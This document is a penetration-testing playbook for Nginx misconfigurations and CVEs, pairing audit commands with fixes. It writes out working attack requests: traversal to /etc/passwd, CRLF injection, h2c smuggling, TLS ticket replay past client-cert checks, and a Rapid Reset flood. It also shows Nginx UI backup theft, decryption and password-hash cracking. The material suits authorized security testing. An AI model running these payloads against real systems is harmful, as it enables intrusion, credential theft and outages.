# Nginx Pentest Field Playbook

## Dynamic modules and local listeners

**When to use:** The target runs an Nginx-derived server (or Nginx with a compiled-in third-party module) and you want to know whether a loopback-only, module-defined directive is a privilege or authz gap.

**Preconditions:** Read access to the live config (`/etc/nginx`, `/usr/local/nginx/conf`), and either local access to the host or a way to read the config.

1. Enumerate listeners and the master/worker identity split:

```bash
ss -ltnp
ps -o user,pid,ppid,cmd -C nginx
nginx -V 2>&1 | tr ' ' '\n' | grep -E 'add-module|module'
nginx -T 2>&1 | grep -nE 'load_module|include|^\s*server_name|^\s*listen'
```

2. Map each `load_module` to the file it pulls in and the directives that module defines (a module may introduce its own directive and request handler):

```bash
nginx -T 2>&1 | grep -n 'load_module'
ls -la /etc/nginx/modules-enabled/ 2>/dev/null
rg -n 'modules-enabled' /etc/nginx/nginx.conf
```

3. Establish the *effective* identity of the handler: `user` sets worker credentials, and a root-owned master process does **not** mean the module's request handler runs as root. Confirm the handler's authorization logic before treating a local request as escalation.

4. Prefer passive enumeration (config + module paths) before sending test requests or loading modules — it avoids state changes on the target.

## Missing root location

**When to use:** You can read the config or infer it from served files; you want to confirm whether the `root` directive is exposed without a `location /` block.

**Preconditions:** A server block whose `root` points at a sensitive directory.

1. Recognize the pattern — `root` at server level with only a specific `location` defined, no `location /`:

```
server {
root /etc/nginx;

location /hello.txt {
try_files $uri $uri/ =404;
proxy_pass http://127.0.0.1:8080/;
}
}
```

2. Confirm exposure with plain GETs against files that should exist under the root:

```bash
curl -i https://target.tld/nginx.conf
curl -i https://target.tld/mime.types
curl -i https://target.tld/sites-enabled/default
```

3. Expand coverage to anything sensitive reachable under that root — other configs, access/error logs, and HTTP basic-auth credential files (htpasswd):

```bash
for p in nginx.conf mime.types sites-enabled/default access.log error.log .htpasswd; do
  code=$(curl -s -o /dev/null -w '%{http_code}' "https://target.tld/$p")
  echo "$code $p"
done
```

4. Flag it even when the root is "less sensitive": a root of `/etc` still yields other config files, logs, and encrypted basic-auth credentials.

## Alias LFI misconfiguration

**When to use:** A `location` uses `alias` with a path that lacks a trailing slash on the location prefix.

**Preconditions:** Config review or black-box probing of an alias-based location.

1. Locate alias directives and compare prefix vs. target trailing slashes:

```bash
nginx -T 2>&1 | grep -nE '^\s*location|^\s*alias'
```

2. Recognize the vulnerable shape (no trailing slash on location):

```
location /imgs {
alias /path/images/;
}
```

3. Probe for traversal (`/imgs../flag.txt` resolves to `/path/images/../flag.txt`):

```bash
curl -i https://target.tld/imgs../flag.txt
curl -i https://target.tld/imgs../etc/passwd
```

4. Use the canonical status-code fingerprint to separate "blocked by filesystem" from "not found":

```
alias../ => HTTP status code 403
alias.../ => HTTP status code 404
alias../../ => HTTP status code 403
alias../../../../../../../../../../../ => HTTP status code 400
```

5. Note the fix for the report: `location /imgs/ { alias /path/images/; }` — the trailing slash on the location prefix is what closes it.

## Unsafe path restriction (deny/allow exact-match)

**When to use:** The config or behavior suggests exact-match restrictions on sensitive paths.

1. Detect exact-match deny blocks in the config:

```bash
nginx -T 2>&1 | grep -nA2 -E 'location\s*=\s*/'
```

2. Note the two shapes to test — exact match on the path and exact match on the path with slash:

```
location = /admin {
deny all;
}

location = /admin/ {
deny all;
}
```

3. Black-box the variants that break exact-match semantics (trailing slash, extra segment, case, encoded slash, dot segment, query string):

```bash
for p in /admin /admin/ /admin// /admin/./ /Admin /admin%2f /admin%00 /admin/..;/admin /admin?x=1; do
  echo "$(curl -s -o /dev/null -w '%{http_code}' "https://target.tld$p") $p"
done
```

4. Confirm the bypass against a known protected resource, not just a status code.

## Unsafe variable use / HTTP request splitting (CRLF injection)

**When to use:** A response header or upstream request is built from `$uri`, `$document_uri`, or a regex capture that can contain attacker-controlled bytes.

**Preconditions:** Config review shows a `return 302 ...$uri;` / `rewrite ... $1` / `proxy_pass ...$uri` pattern.

1. Find variable interpolation into headers and upstream URIs:

```bash
nginx -T 2>&1 | grep -nE '\$uri|\$document_uri|\$request_uri|\$[0-9]'
```

2. Recognize the vulnerable redirect pattern:

```
location / {
return 302 https://example.com$uri;
}
```

3. Send encoded CR/LF in the path and inspect the response for an injected header:

```bash
curl -i 'http://localhost/%0d%0aDetectify:%20clrf'
```

Expected shape on a vulnerable host:

```
HTTP/1.1 302 Moved Temporarily
Server: nginx/1.19.3
Content-Type: text/html
Content-Length: 145
Connection: keep-alive
Location: https://example.com/
Detectify: clrf
```

4. Black-box detect the variable echo with method-token differential (any method → any code; `H` → 400):

```bash
curl -i https://example.com/%20X
curl -i https://example.com/%20H
```

5. Extended probes:

```bash
curl -i 'http://company.tld/%20HTTP/1.1%0D%0AXXXX:%20x'
curl -i 'http://company.tld/%20HTTP/1.1%0D%0AHost:%20x'
```

6. Audit known-dangerous rewrite/proxy patterns (variable present in the final URL, in a query parameter, or in an S3 upstream):

```
location ^~ /lite/api/ {
proxy_pass http://lite-backend$uri$is_args$args;
}

location ~ ^/dna/payment {
rewrite ^/dna/([^/]+) /registered/main.pl?cmd=unifiedPayment&context=$1&native_uri=$uri break;
proxy_pass http://$back;
}

location /s3/ {
proxy_pass https://company-bucket.s3.amazonaws.com$uri;
}
```

7. Do not assume `$request_uri` is a universal fix: it preserves the raw URI, so validate the destination context and reject CR/LF and ambiguous path encodings.

8. Check regex captures for a space exclusion (the difference between the vulnerable and non-vulnerable shapes):

```
location ~ /docs/([^/])? { … $1 … } - Vulnerable
location ~ /docs/([^/\s])? { … $1 … } - Not vulnerable (checking spaces)
location ~ /docs/(.*)? { … $1 … } - Not vulnerable
```

## Nginx variable disclosure via SSI filter

**When to use:** You want to know whether a user-supplied header is printed as an Nginx variable (SSI filter module behavior).

1. Send a `Referer` containing a `$variable` token and grep for the expansion:

```bash
curl -H 'Referer: bar' http://localhost/foo$http_referer | grep 'foobar'
```

2. If the output contains `foobar`, the request was treated as an Nginx variable and the value was reflected — treat any such interpolation as attacker-controlled.
3. Sweep other headers/paths with the same payload pattern (e.g. `$http_user_agent`, `$http_x_forwarded_for`) to map the affected surface.

## LFI via `try_files` with `$uri$args`

**When to use:** A location's `try_files` candidate list includes `$uri$args` (or `$args` concatenated into a path).

**Preconditions:** Nginx built with debug logging (`--with-debug`) shows the tested paths; black-box works without it.

1. Find the pattern:

```bash
nginx -T 2>&1 | grep -nE 'try_files'
```

2. Recognize the vulnerable form:

```
location / {
try_files $uri$args $uri$args/ /index.html;
}
```

3. Trigger traversal through the query string:

```
GET /?../../../../../../../../etc/passwd HTTP/1.1
Host: example.com
```

```bash
curl -i 'https://example.com/?../../../../../../../../etc/passwd'
```

4. Confirm the resolved path via debug log (needs a debug build):

```
2025/07/11 15:49:16 [debug] 79694#79694: *4 trying to use file: "/../../../../../../../../etc/passwd" "/var/www/html/public/../../../../../../../../etc/passwd"
2025/07/11 15:49:16 [debug] 79694#79694: *4 try file uri: "/../../../../../../../../etc/passwd"
2025/07/11 15:49:16 [debug] 79694#79694: *4 http filename: "/var/www/html/public/../../../../../../../../etc/passwd"
2025/07/11 15:49:16 [debug] 79694#79694: *4 HTTP/1.1 200 OK
```

5. Remember `try_files` semantics: candidates are checked in order and the first existing file is served; the last argument is the fallback.

## Raw backend response reading

**When to use:** Nginx hides backend errors/headers via `proxy_intercept_errors` + `proxy_hide_header`, and you want to leak the raw backend response.

**Preconditions:** A reverse proxy to a backend that returns custom headers on error (uWSGI-style apps are common).

1. Note the hiding configuration:

```
http {
error_page 500 /html/error.html;
proxy_intercept_errors on;
proxy_hide_header Secret-Header;
}
```

2. Baseline with a valid request — headers should be stripped:

```bash
curl -i https://target.tld/
```

3. Send a malformed HTTP request so Nginx forwards it as-is and the backend's raw response passes through untouched:

```bash
printf 'GET / HTTP/1.1\r\nHost: target.tld\r\nBad-Header\r\n\r\n' | nc target.tld 80
printf 'INVALID / HTTP/1.1\r\nHost: target.tld\r\n\r\n' | nc target.tld 80
```

4. Look for the hidden header/body (e.g. `Secret-Header: secret-info` and the raw error body) in the response.

## `merge_slashes off` as a hidden traversal enabler

**When to use:** A reverse proxy in front of an app with LFI risk, where path normalization matters.

**Preconditions:** `merge_slashes off;` present in `http`/`server` scope.

1. Confirm the setting:

```bash
nginx -T 2>&1 | grep -n 'merge_slashes'
```

2. Compare normalized vs. non-normalized requests to expose backend behavior the default masked:

```bash
curl -i 'https://target.tld/api//public/info'
curl -i 'https://target.tld/api/../public/info'
```

3. Do not treat `merge_slashes off` as a fix and do not assume `on` is one either: align proxy and backend canonicalization, reject ambiguous paths, and enforce authorization on the canonical route.

## proxy_pass path normalization & encoded slash confusion

**When to use:** A prefix `location` is combined with a `proxy_pass` that also carries a URI path.

**Preconditions:** Pattern of the form `location /prefix/ { proxy_pass http://upstream/; }`.

1. Find all such blocks and note the URI part of `proxy_pass`:

```bash
nginx -T 2>&1 | grep -nE 'location|proxy_pass'
```

2. Understand the normalization rule: when a URI is present in `proxy_pass`, Nginx forwards the *normalized* request URI (percent-decoded, dot-segments collapsed) to the backend.

3. Black-box compare a legitimate public path with an encoded traversal variant:

```bash
curl -i https://target.tld/api/public/info
curl -i https://target.tld/api/public%2F%2E%2E%2Fsecret
curl -i https://target.tld/api/foo%2F%2E%2E%2F
```

4. Interpret the diff: a different upstream route, a login page, an admin-only response, or a cacheable private object indicates the prefix was stripped after normalization → backend ACL bypass / cache-key confusion / broken client-side mitigations.

5. Prioritize blocks where the upstream serves both public and internal routes, or where Nginx enforces path-based authorization:

```
location /prefix/ {
proxy_pass http://upstream/;
}

location /prefix/ {
proxy_pass http://upstream/app/;
}
```

6. Safer forwarding patterns to recommend: omit the URI part (`proxy_pass http://backend;`) when no rewrite is needed, or define one explicit canonical form that is both authorized and forwarded. `$request_uri` preserves the original path and arguments; rewrite processing uses normalized URI state — forwarding the raw value is itself unsafe unless encoded separators and dot segments are rejected.

## Malicious upstream response headers (X-Accel family)

**When to use:** An upstream under partial control (or user-controlled data reaching upstream headers) can influence Nginx's internal handling.

**Preconditions:** `root` at or near filesystem root, or an `X-Accel-Redirect` target reachable from the worker.

1. List the behavior-changing headers: `X-Accel-Redirect` (internal redirect to a location), `X-Accel-Buffering`, `X-Accel-Charset`, `X-Accel-Expires`, `X-Accel-Limit-Rate`.

2. Test `X-Accel-Redirect` for path traversal — with `root /`, a response header of `X-Accel-Redirect: .env` makes Nginx serve `/.env`:

```bash
curl -i -H 'X-Accel-Redirect: .env' https://target.tld/
```

3. Validate against a controlled upstream or an app that reflects request data into response headers; then confirm the served content is the file, not the header value.
4. Treat `X-Accel-Redirect` reaching an internal-only `location` as an authz bypass path.

## Missing default in `map` directive

**When to use:** A `map` block is used for authorization control and has no `default` entry.

1. Find map blocks and check for a `default` key:

```bash
nginx -T 2>&1 | grep -nE 'map |default '
```

2. Recognize the vulnerable shape:

```
http {
map $uri $mappocallow {
/map-poc/private 0;
/map-poc/secret 0;
/map-poc/public 1;
}
}

server {
location /map-poc {
if ($mappocallow = 0) {return 403;}
return 200 "Hello. It is private area: $mappocallow";
}
}
```

3. Probe an undefined URI under the mapped prefix — without `default`, the empty value does not equal `0`, so the deny branch is skipped:

```bash
curl -i https://target.tld/map-poc/anything-not-mapped
```

4. Recommend setting an explicit `default` (e.g. `default 0;`) in the map.

## DNS spoofing via `resolver`

**When to use:** Nginx resolves upstream names dynamically and you can intercept or influence the DNS path.

**Preconditions:** A `resolver` directive is configured, and traffic to that resolver can be intercepted/spoofed.

1. Find the resolver and upstream names:

```bash
nginx -T 2>&1 | grep -nE 'resolver|server_name|proxy_pass https?://[a-zA-Z]'
```

2. Note the effective configuration, e.g. `resolver 8.8.8.8;`. Spoofing is ineffective if resolution targets `127.0.0.1`.
3. Test cache poisoning by returning a controlled answer for the resolved name and checking whether the host serves attacker-chosen content/backend.

## `proxy_pass` with `internal` locations

**When to use:** You want to confirm whether `internal;` locations are reachable from the outside.

1. Locate internal locations and their callers:

```bash
nginx -T 2>&1 | grep -nE 'location|internal;'
```

2. Attempt direct access (should be 404/403):

```bash
curl -i https://target.tld/internal-path
```

3. Look for a reachable path that internally redirects into the internal location (e.g. via `X-Accel-Redirect`, `error_page`, `try_files` fallback, or a rewrite), then follow it.

## h2c smuggling via `proxy_set_header Upgrade/Connection`

**When to use:** The reverse proxy passes `Upgrade` and `Connection` headers to the backend.

**Preconditions:** `proxy_http_version 1.1;` plus `proxy_set_header Upgrade $http_upgrade;` and `proxy_set_header Connection $http_connection;` pointing at a backend.

1. Confirm the vulnerable shape:

```
server {
listen 443 ssl;
server_name localhost;

ssl_certificate /usr/local/nginx/conf/cert.pem;
ssl_certificate_key /usr/local/nginx/conf/privkey.pem;

location / {
proxy_pass http://backend:9999;
proxy_http_version 1.1;
proxy_set_header Upgrade $http_upgrade;
proxy_set_header Connection $http_connection;
}

location /flag {
deny all;
}
```

2. Note the key property: even if `proxy_pass` carries a path (e.g. `http://backend:9999/socket.io`), the upgraded tunnel is established to `http://backend:9999`, and the tunneled protocol can reach *any* path on that host — the path in `proxy_pass` does not constrain subsequent tunneled requests.

3. Send a cleartext HTTP/2 upgrade request carrying a forbidden path:

```bash
curl -i --http2-prior-knowledge -H 'Connection: Upgrade' -H 'Upgrade: h2c' https://target.tld/flag
curl -i --http2-prior-knowledge --request-target /flag -H 'Connection: Upgrade' -H 'Upgrade: h2c' https://target.tld/
```

4. Success indicator: content from `/flag` (or another `deny all` location) despite the tunnel being established on the unprotected location.

## HTTP/2 upstream request injection via `proxy_set_body`

**When to use:** Nginx speaks HTTP/2 to the backend and rebuilds the request body from user-controlled variables.

**Preconditions:** `proxy_http_version 2;` **and** `proxy_set_body` fed by request parameters, headers, or captures. Relevant to the 2026 advisory window (CVE-2026-42926-style behavior) — verify the exact patch level of your build.

1. Audit the combination:

```bash
nginx -T 2>&1 | grep -nE 'proxy_http_version|proxy_set_body'
```

2. Recognize the audit pattern:

```
location /api/relay {
proxy_pass http://backend;
proxy_http_version 2;
proxy_set_body $arg_data;
}
```

3. Determine reachability: does any user-controlled value reach `proxy_set_body`? Does the upstream speak HTTP/2 (gRPC / HTTP/2 gateway)?
4. Probe with unusually large values and compare upstream behavior to Nginx access logs:

```bash
curl -i -X POST 'https://target.tld/api/relay?data=$(python3 -c "print('A'*100000)")' --data ''
```

5. Indicators: upstream-only `RST_STREAM` / `GOAWAY`, backend responses that don't match the Nginx access log, or upstream parsing more than one logical frame from a single proxied request.

## HTTP/3 QUIC module remote DoS / memory leak (2024)

**When to use:** The target may expose HTTP/3 (QUIC) via the experimental module.

**Preconditions:** `ngx_http_v3_module` compiled in **and** a `listen ... quic` socket exposed. Vulnerable builds: 1.25.0–1.25.5 and 1.26.0; fixed in 1.27.0 / 1.26.1. Memory disclosure (CVE-2024-34161) additionally requires MTU > 4096 bytes.

1. Fingerprint the build and listeners:

```bash
nginx -V 2>&1 | grep -i http_v3
rg -n "listen .*quic" /etc/nginx/
```

2. Detect HTTP/3 advertisement remotely:

```bash
curl -sSI https://target.tld/ | grep -i 'alt-svc'
```

3. Confirm with a UDP/443 QUIC handshake attempt; then fuzz handshake and STREAM frames with custom `quiche-client` / `nghttp3` payloads to trigger worker crashes and force log leakage.
4. Watch for worker restarts (master respawns workers) and for sensitive data appearing in error/access logs.

## Configuration-gated script and QPACK memory corruption

**When to use:** A public CVE/RCE PoC claims a local nginx RCE — you need to decide whether it applies to the live deployment.

**Preconditions:** Ability to run `nginx -V`, `nginx -T`, and (ideally) to rebuild an isolated matching build with ASan.

1. Collect build flags and the fully expanded config:

```bash
nginx -V 2>&1
nginx -T 2>&1 > /tmp/nginx-expanded.conf
```

2. Rewrite/script two-pass size mismatch — look for a rewrite replacement containing `?` followed by `set` expansion of a regex capture, and overlapping captures like `^/((.*))$` expanded as `$1$2`:

```bash
rg -n 'rewrite .*\$\d' /tmp/nginx-expanded.conf
```

3. Stream SNI capture state — look for `stream` blocks combining `ssl_preread`, a regex-backed `map`, and unnamed captures such as `$1`:

```bash
rg -n -A15 'ssl_preread' /tmp/nginx-expanded.conf
```

4. HTTP/3 QPACK — look for an explicit `listen ... quic` listener:

```bash
rg -n 'listen .*quic' /tmp/nginx-expanded.conf
```

5. Parse directive relationships with a syntax-aware tool such as `ngxray`; confirm the exact rewrite/capture, map/reflection, or QUIC-listener relationship the exploit requires.
6. Reproduce in an isolated matching build with ASan, then repeat with production mitigations enabled.
7. Assess the PoC's leak assumptions: does it obtain heap / PIE / Nginx / libc bases at runtime, assume ASLR disabled, or hardcode addresses for one build? Hardcoded addresses typically turn RCE into a repeatable worker crash.
8. Record worker identity and restart behavior — RCE normally lands in the worker context; the master may replace a crashed worker.

## TLS session resumption bypass of client-cert auth (CVE-2025-23419)

**When to use:** Multiple vhosts, one of which enforces `ssl_verify_client`, share a TLS 1.3 session cache/tickets.

**Preconditions:** nginx 1.11.4–1.27.3 built with OpenSSL, TLS 1.3 session cache shared across vhosts (`ssl_session_cache shared:SSL;` plus `ssl_session_tickets on;`).

1. Create a TLS session on the public vhost and save the ticket:

```bash
openssl s_client -connect public.example.com:443 -sess_out ticket.pem
```

2. Replay that ticket against the mTLS vhost before expiry:

```bash
openssl s_client -connect admin.example.com:443 -sess_in ticket.pem -ign_eof
```

3. Success indicator: the second handshake completes **without** presenting a client certificate and protected locations are served.
4. Audit for mixed `server_name` blocks sharing session cache/tickets, admin/API blocks inheriting public-host session settings, and automation that enables TLS 1.3 resumption globally.

## HTTP/2 Rapid Reset resilience (CVE-2023-44487 behavior)

**When to use:** The host raises HTTP/2 concurrency/keepalive limits, making single-connection stream flooding cheap.

**Preconditions:** `http2_max_concurrent_streams` or `keepalive_requests` set substantially above defaults (defaults: 128 concurrent streams, 1000 keepalive requests).

1. Inspect the risky knobs:

```bash
rg -n "http2_max_concurrent_streams" /etc/nginx/
rg -n "keepalive_requests" /etc/nginx/
```

2. Confirm HTTP/2 is advertised and measure the effective limits:

```bash
curl -sSI --http2 https://target.tld/ | grep -i 'HTTP/2'
```

3. From one HTTP/2 client, loop stream creation with immediate `RST_STREAM` to keep CPU pegged without hitting the concurrency ceiling. Watch worker CPU, request latency, and error rates.
4. Also check other HTTP/2 framing DoS vectors (CONTINUATION flood, server-triggered resets).

## Optional mp4 module attack surface

**When to use:** The target uses Nginx pseudo-streaming (`mp4;`) or serves attacker-influenced media.

**Preconditions:** `ngx_http_mp4_module` compiled in (not built by default). CVE-2024-7347 (2024) and later 2026 advisories affect this module.

1. Triage the build and usage:

```bash
nginx -V 2>&1 | grep -o -- '--with-http_mp4_module'
rg -n '^\s*mp4\s*;' /etc/nginx /usr/local/nginx/conf 2>/dev/null
```

2. If both hit, test every upload-to-stream path with a crafted MP4 for a worker crash — i.e. treat it as an Nginx-side crash surface, not just an application media-parser bug.

## Nginx UI pre-auth backup export + crypto material leakage

**When to use:** The target exposes an Nginx UI admin panel (a separate product, not the Nginx daemon).

**Preconditions:** Nginx UI < 2.3.3; the backup export endpoint may be reachable unauthenticated and may leak the AES-256-CBC key/IV via the `X-Backup-Security` header.

1. Fingerprint the version from the SPA assets:

```bash
curl -s http://admin.example/ | grep -oP 'assets/index-[^"]+\.js'
curl -s "http://admin.example/assets/index-$(curl -s http://admin.example/ | grep -oP 'assets/index-[^"]+\.js' | head -1 | sed 's/.*index-//;s/\.js$//').js" | grep -oP 'version[-\w]*\.js'
curl -s http://admin.example/assets/version.js
```

A literal such as `const t="2.3.2"` is enough to confirm the vulnerable range pre-auth.

2. Probe the API directly (most `/api/*` routes return 403, but backup-style routes may not):

```bash
curl -s http://admin.example/api/install
curl -s -D headers.txt -o backup.zip http://admin.example/api/backup
grep -i '^X-Backup-Security:' headers.txt
unzip -l backup.zip
```

3. If `X-Backup-Security` is present, it is `base64(key):base64(iv)` — decode and validate lengths (32-byte key, 16-byte IV):

```bash
KEY_B64=' '; IV_B64=' '
KEY_HEX=$(printf '%s' "$KEY_B64" | base64 -d | xxd -p -c 0)
IV_HEX=$(printf '%s' "$IV_B64" | base64 -d | xxd -p -c 0)
unzip backup.zip -d backup
openssl enc -aes-256-cbc -d -in backup/hash_info.txt -out hash_info.txt -K "$KEY_HEX" -iv "$IV_HEX"
openssl enc -aes-256-cbc -d -in backup/nginx.zip -out nginx_dec.zip -K "$KEY_HEX" -iv "$IV_HEX"
openssl enc -aes-256-cbc -d -in backup/nginx-ui.zip -out nginx-ui_dec.zip -K "$KEY_HEX" -iv "$IV_HEX"
```

4. Post-exploitation on the recovered material:

```bash
unzip nginx-ui_dec.zip -d nginx-ui
sqlite3 nginx-ui/database.db 'select name,password from users;'
hashcat -m 3200 hashes.txt
```

5. Mine `nginx_dec.zip` for reverse-proxy/vhost details, and `nginx-ui_dec.zip` for `app.ini`, `database.db`, API tokens, and certificate material.

## Access rules bypassed by an early return or redirect

**When to use:** Config review or black-box testing where `allow`/`deny`, `auth_basic`, or `auth_request` sit in a location that also has `return` or a redirecting `rewrite`.

**Preconditions:** Nginx request-phase ordering — `return`/rewrite runs in the rewrite phase, *before* the access phase.

1. Find the combination:

```bash
nginx -T 2>&1 | grep -nE 'allow |deny |auth_basic|auth_request|return |rewrite '
```

2. Recognize the vulnerable shape:

```
location /private/ { allow 127.0.0.1; deny all; return 200 "ok"; }
```

A rewrite to an absolute URL can likewise redirect clients that the access rule appears to deny.

3. Confirm from a disallowed IP with no credentials:

```bash
curl -i https://target.example/private/
```

4. Static check:

```bash
gixy --tests return_bypasses_allow_deny /etc/nginx/nginx.conf
```

5. Fix guidance: move protected responses into a content handler (e.g. `try_files`/`alias`/`proxy_pass`) that runs after the access phase.

## Security headers lost in nested locations

**When to use:** You want to verify CSP/HSTS actually reach clients on all paths.

**Preconditions:** Config review of `add_header` at http/server scope vs. nested locations or `if in location`.

1. Map `add_header` usage:

```bash
nginx -T 2>&1 | grep -nE 'add_header|^\s*(http|server|location)'
```

2. Behavior to check: by default one child `add_header` **replaces** the entire inherited set, so a local `Cache-Control` can silently drop a parent `Content-Security-Policy` or `Strict-Transport-Security`. `add_header` without `always` also skips many error responses.

3. Black-box compare a parent path with a sibling path of the same status code:

```bash
curl -sSI https://target.example/ | rg -i 'content-security-policy|strict-transport-security'
curl -sSI https://target.example/static/ | rg -i 'content-security-policy|strict-transport-security'
```

4. Static check and version caveat:

```bash
gixy --tests add_header_redefinition /etc/nginx/nginx.conf
```

On Nginx 1.29.3+, check whether `add_header_inherit merge` intentionally changes this behavior before reporting.

## Static analyzers

**When to use:** You have a config file on disk and want automated misconfiguration discovery.

1. Use `gixy` / `gixy-ng` / Gixy-Next (actively maintained forks of GIXY) for directives, insecure patterns, and hardening gaps:

```bash
gixy /etc/nginx/nginx.conf
gixy --tests return_bypasses_allow_deny,add_header_redefinition /etc/nginx/nginx.conf
```

2. Use `Nginxpwner` for a quick sweep of common Nginx misconfigurations.
3. Build a local lab to validate findings offline before touching the client target (a Docker-based deliberately-vulnerable Nginx image is a common choice).
4. Treat analyzer output as hypotheses; confirm each finding with a live request and a config excerpt before reporting.
